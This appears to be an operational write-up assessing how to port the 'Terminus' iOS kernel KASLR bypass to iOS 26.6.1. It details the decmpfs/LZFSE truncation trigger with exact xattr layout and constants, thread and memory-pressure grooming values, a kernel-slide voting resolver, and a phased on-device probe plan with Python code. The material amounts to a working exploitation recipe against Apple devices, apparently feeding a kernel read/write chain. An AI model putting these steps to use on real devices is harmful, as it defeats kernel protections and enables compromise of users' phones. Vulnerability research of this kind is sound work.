# Terminus KASLR Bypass — Portability to iOS 26.6.1

Date: 2026-12-26
Source: github.com/Revealer-team/Terminus (sources/kaslr/)

## TL;DR

The Terminus KASLR bypass exploits **decmpfs** (Apple's transparent file
compression), not the ANE. A truncated LZFSE "bvxn" stream forces the kernel
decompressor to allocate pages from the free list without zeroing them. Those
pages carry kernel stack return addresses. The technique uses only standard
filesystem ops (`pread`, `setxattr`, `chflags`) — no IOKit, no special
entitlements.

**Verdict: HIGH probability of working on 26.6.1.** The decmpfs subsystem and
LZFSE decompressor are core kernel infrastructure present since iOS 9. The
README says the fix landed in 27.3 beta 1 but does not say the bug was
introduced in 27.x — this is a long-standing uninitialized-page issue. The
only uncertainty is whether Apple silently hardened this path in a 26.x point
release.

---

## The Bug

When a file has the `com.apple.decmpfs` xattr and `UF_COMPRESSED` flag, the
kernel decompresses it on read through `AppleFSCompressionTypeZlib.kext`.
If the compressed stream (LZFSE "bvxn" block) is truncated, the decompressor
stops early but the kernel still maps the full requested range (65536 bytes =
4 × 16 KiB pages). Pages the decompressor never wrote to retain whatever data
they had when the page allocator handed them out.

Kernel stacks are wired page allocations, NOT zone allocations. When threads
exit, their stack pages go to the free page list **without zeroing** (the zone
allocator zeros on free, the page allocator does not). Those pages carry saved
frame records (x29/x30 pairs) with kernel return addresses.

## The Trigger (leak.c)

```
Setup:
1. Build 698 bytes of plaintext: plain[i] = 0x80 + i % 26
2. LZFSE-encode → produces "bvxn" block
3. Truncate last 22 bytes (CUT = 22)
4. Build decmpfs xattr:
   offset 0: magic  = 0x636d7066 ("fpmc" LE)
   offset 4: type   = 11          (LZFSE inline in xattr)
   offset 8: usize  = 65536       (claimed uncompressed size)
   offset 16: truncated LZFSE stream
5. Create file, setxattr("com.apple.decmpfs", ...), chflags(UF_COMPRESSED)
6. Open read-only, mmap(MAP_SHARED, 65536)

Each leak attempt:
1. msync(map, 65536, MS_INVALIDATE)  — drop cached pages
2. pread(fd, buf, 65536, 0)          — kernel decompresses into fresh pages
3. Check buf for bytes ≠ plaintext and ≠ 0 → those are leaked kernel data
```

Constants: PLAIN=698, CUT=22, SIZE=65536, MAXMISS=64.
`leak_kpage_off = 0` (leaked bytes start on a 16 KiB page boundary).

## The Grooming (kaslr_slide.c)

To populate the free page list with stack pages:

1. **Park 800 threads** (PARK=800) — each allocates a 16 KiB kernel stack
2. **Release them** — stacks go to free page list
3. **Memory pressure**: allocate near jetsam edge (SQ_APP_MARGIN=384 MiB from
   `os_proc_available_memory()`) in 16 MiB chunks → triggers `stack_collect()`
   → pages move to general free list
4. **Trigger leak** → decompressor grabs those pages

Tuning: PARK_POOL=1900 (kern.num_taskthreads ≈ 2048), 5 s stack tick.

## The Slide Resolver

**Static side** — kernelcache analysis:
- Parse Mach-O, find `__TEXT_EXEC` segment
- Scan for call instructions: BL, BLR, BLRAA/BLRAB, BLRAAZ/BLRABZ
- Record return address (instruction after call) for each
- Bucket by low 14 bits (SLIDE_ALIGN = 0x4000)

**Runtime side** — leaked page analysis:
- Walk each 16 KiB page at 16-byte steps
- Identify frame-record chains: x29 (unsigned, no PAC) pointing within same
  page, strictly increasing offset, 16-byte aligned, minimum 3 links
- For each saved x30 (LR), use low 32 bits (PAC signature in upper bits)
- Vote for slide = `(disclosed_lo32 - candidate_ra_lo32) / 0x4000`

**Stop condition**: best vote ≥ 12 AND ≥ 2× runner-up.
Slide range: 4 GiB (NSLIDES = 2^18 × 0x4000).

**Build verification**: compares kernelcache LC_UUID against `kern.uuid` sysctl.

## 26.6.1 Portability Assessment

### What MUST work (high confidence)

| Requirement | 26.6.1 status |
|---|---|
| decmpfs subsystem present | YES — core since iOS 3 |
| LZFSE decompressor in kernel | YES — core since iOS 9 |
| `setxattr("com.apple.decmpfs", ...)` | YES — standard filesystem op |
| `chflags(UF_COMPRESSED)` | YES — APFS supports this |
| `pread` on compressed file | YES — standard |
| `msync(MS_INVALIDATE)` | YES — standard |
| `hw.pagesize == 16384` | YES — A18 uses 16K pages |
| Free-list pages not zeroed | VERY LIKELY — this is the core bug, fixed in 27.3 |
| Kernel stacks = wired pages (not zone) | YES — standard XNU design |

### What needs verification

| Item | Risk | How to check |
|---|---|---|
| `kern.stack_size == 16384` | Low — standard on arm64 | `sysctl kern.stack_size` on device |
| Sandbox allows setxattr + chflags | Medium — ResearchHost has filesystem access | Empirical probe |
| decmpfs type=11 (LZFSE inline) supported | Low — documented type | Empirical |
| `os_proc_available_memory()` available | Low — public API | Compile check |
| KVA band = 0xFFFFFF0000000000 | Low — standard arm64e | Check kernelcache __TEXT base |

### What needs adaptation

1. **Kernelcache**: Must use the exact 23G83 (iPhone17,4) kernelcache for
   return-address matching. Need to obtain and parse it.

2. **Thread/memory tuning**: PARK=800 and SQ_APP_MARGIN=384 MiB were tuned
   for 27.x on specific devices. iPhone 16 Plus has 8 GB RAM — the margin may
   need adjustment. ResearchHost has `kernel.increased-memory-limit`.

3. **KVA_BAND**: Default `0xFFFFFF0000000000`, adjusted from kernelcache base.
   Need to verify for 26.6.1 arm64e.

## Probe Plan for ResearchHost

### Phase 1: Feasibility (can we trigger decmpfs?)

```python
# Step 1: Check sysctls
import subprocess
for k in ['hw.pagesize', 'kern.stack_size', 'kern.uuid']:
    r = subprocess.run(['sysctl', k], capture_output=True, text=True)
    print(r.stdout.strip())

# Step 2: Try setxattr + chflags + pread on a compressed file
import os, struct
path = '/tmp/decmpfs_test'
with open(path, 'w') as f:
    f.write('')  # empty file

# Build minimal decmpfs xattr (type=3 = uncompressed inline, simplest)
magic = 0x636d7066
hdr = struct.pack('<IIQ', magic, 3, 5) + b'hello'
# setxattr
os.setxattr(path, 'com.apple.decmpfs', hdr)
# chflags UF_COMPRESSED = 0x0020
os.chflags(path, 0x0020)
# read back
with open(path, 'rb') as f:
    data = f.read()
    print(f'Read {len(data)} bytes: {data}')
```

### Phase 2: LZFSE truncation test

If Phase 1 works, build the actual truncated bvxn stream and check if
bytes beyond the plaintext range contain non-zero data (kernel residue).

### Phase 3: Full slide resolver

Port kaslr_slide.c logic, obtain 23G83 kernelcache, resolve slide.

## Files

- Terminus source: `sources/kaslr/leak.c` (155 lines), `kaslr_slide.c` (992 lines)
- Headers: `leak.h` (48 lines), `kaslr_slide.h` (42 lines)
- KRW API: `sources/krw/krw.h` (104 lines)
